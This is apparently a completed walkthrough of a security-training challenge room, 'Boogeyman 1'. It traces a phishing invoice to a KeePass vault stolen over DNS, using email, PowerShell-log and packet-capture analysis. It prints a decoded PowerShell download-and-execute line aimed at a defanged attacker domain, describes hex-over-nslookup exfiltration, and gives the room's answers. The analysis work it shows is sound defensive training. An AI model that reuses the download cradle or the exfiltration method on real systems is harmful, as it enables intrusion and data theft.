# TryHackMe Room: Boogeyman 1

**Path:** SOC Level 1  
**Module Type:** Challenge + Practical (Phishing to Exfiltration)  
**Difficulty:** Intermediate  
**Status:** Completed  

---

# Summary

A finance employee at **Quick Logistics LLC** opens a fake invoice. The investigation uses the email, PowerShell logs and a packet capture.

It covers:

- Email header analysis
- LNK payloads
- PowerShell log analysis with `jq`
- DNS exfiltration

> One invoice led to a password vault **leaving over DNS**

Attacker domains are defanged. The recovered password and card number are redacted.

---

# Rooms in This Module

| Order | Section | Primary Focus | Status |
|------|--------|--------------|--------|
| 1 | Introduction | Artefacts and tools | ✔ |
| 2 | Email Analysis | Headers and attachment | ✔ |
| 3 | Endpoint Security | PowerShell logs | ✔ |
| 4 | Network Traffic Analysis | Exfiltration | ✔ |

---

# Key Concepts Covered

- Look-alike domains
- Third party mail relays
- Encoded LNK arguments
- Hex over DNS

---

# Room Notes & Task Breakdown

Artefacts in `/home/ubuntu/Desktop/artefacts`: `dump.eml`, `powershell.json`, `capture.pcapng`.

---

## Task 2: Email Analysis

**Room Objective:**  
Analyse the phishing email and its attachment.

---

### Key Learning

- Headers identify the sender, the LNK identifies the intent
- Check relay and signing headers
- Extract the attachment safely

---

```bash
lnkparse <file>.lnk
```

Open the EML in Thunderbird or decode the attachment manually, then extract the protected archive.

---

The password in the mail body is a deliberate way to stop gateways opening the archive.

---

### Q1: What email address sent the phishing email?

`agriffin@bpakcaging[.]xyz`

**Explanation:**  
The domain misspells "packaging", imitating the real partner.

---

### Q2: What is the victim's email address?

`julianne.westcott@hotmail.com`

**Explanation:**  
Recipient in the headers.

---

### Q3: What third party mail relay was used?

`elasticemail`

**Explanation:**  
Shown in the DKIM-Signature and List-Unsubscribe headers.

---

### Q4: What is the name of the file inside the encrypted attachment?

`Invoice_20230103.lnk`

**Explanation:**  
A shortcut posing as an invoice.

---

### Q5: What is the password of the attachment?

`Invoice2023!`

**Explanation:**  
Supplied to the victim in the email, which also hides the content from scanners.

---

### Q6: What is the encoded payload in the Command Line Arguments field?

The encoded string is left out so this file does not carry a live payload. Decoded (UTF-16, Base64):

```text
iex (new-object net.webclient).downloadstring('hxxp://files[.]bpakcaging[.]xyz/update')
```

**Explanation:**  
Downloads a script and runs it in memory.

---

### Insight

> A password protected invoice is a warning in itself

---

### Common Struggles

- Not extracting the LNK before reading its arguments

---

## Task 3: Endpoint Security

**Room Objective:**  
Follow the activity in the PowerShell logs.

---

### Key Learning

- Script block logs show the attacker's commands in order
- Parse JSON with `jq`
- Note each downloaded tool

---

```bash
cat powershell.json | jq -s -c 'sort_by(.Timestamp) | .[]'
cat powershell.json | jq '{ScriptBlockText}'
```

Sorting by time first makes the sequence readable.

---

Sorted by time they read as a session: download a tool, survey the host, open the notes database, take the password vault.

---

### Q1: What domains were used for file hosting and C2?

`cdn[.]bpakcaging[.]xyz,files[.]bpakcaging[.]xyz`

**Explanation:**  
Both appear in the script blocks.

---

### Q2: What enumeration tool was downloaded?

`seatbelt`

**Explanation:**  
A host survey tool.

---

### Q3: What file was accessed with sq3.exe?

`C:\\Users\\j.westcott\\AppData\\Local\\Packages\\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\\LocalState\\plum.sqlite`

**Explanation:**  
A SQLite database, with backslashes escaped as the question asks.

---

### Q4: What software uses this file?

`Microsoft Sticky Notes`

**Explanation:**  
Shown by the package path. Users often keep passwords in notes.

---

### Q5: What is the name of the exfiltrated file?

`protected_data.kdbx`

**Explanation:**  
From the exfiltration commands.

---

### Q6: What type of file uses the .kdbx extension?

`keepass`

**Explanation:**  
A KeePass password database.

---

### Q7: What encoding was used during exfiltration?

`hex`

**Explanation:**  
The file is converted so it fits in DNS names.

---

### Q8: What tool was used for exfiltration?

`nslookup`

**Explanation:**  
Each query carries a chunk of data.

---

### Insight

> The commands explain what the packets will contain

---

### Common Struggles

- Reading events out of order

---

## Task 4: Network Traffic Analysis

**Room Objective:**  
Confirm the impact from the capture.

---

### Key Learning

- Rebuild what left from DNS queries
- DNS queries carry hex chunks
- The recovered file confirms impact

---

Follow HTTP streams for commands and output, and collect the DNS query names to rebuild the file.

```bash
tshark -r capture.pcapng -Y "dns.qry.name contains bpakcaging" -T fields -e dns.qry.name
```

---

### Q1: What software hosts the attacker's file server?

`python`

**Explanation:**  
Shown in the server response header.

---

### Q2: What HTTP method returns the command output to the C2?

`POST`

**Explanation:**  
Output is sent in the request body.

---

### Q3: What protocol was used for exfiltration?

`dns`

**Explanation:**  
Matches the `nslookup` commands.

---

### Q4: What is the password of the exfiltrated file?

`[redacted]`

**Explanation:**  
Found in the earlier command output that read the notes database.

---

### Q5: What credit card number is stored in the file?

`[redacted]`

**Explanation:**  
Read after rebuilding the database and opening it with the password.

---

### Insight

> A strong vault password gave no protection once it was written in a sticky note

---

### Common Struggles

- Reading the JSON logs unsorted
- Rebuilding the file with duplicated or missing DNS chunks
- Forgetting the attachment is encoded as UTF-16

---

# Tools / Technologies Introduced

- Thunderbird, LNKParse3
- jq, Wireshark, Tshark

---

# Investigation Cheat Sheet

| Artefact | Answers |
|---------|---------|
| EML | Who sent what |
| LNK | What would run |
| PowerShell logs | What did run |
| PCAP | What left |

---

# Reflection

Moving from email to host to network showed the full impact, not only the infection.

> **Phish → Execute → Collect → Exfiltrate**

### From a SOC / DFIR POV

- Treat every credential in the vault and the card as exposed
- Search other finance mailboxes for the same message
- Monitor DNS for long, repetitive query names
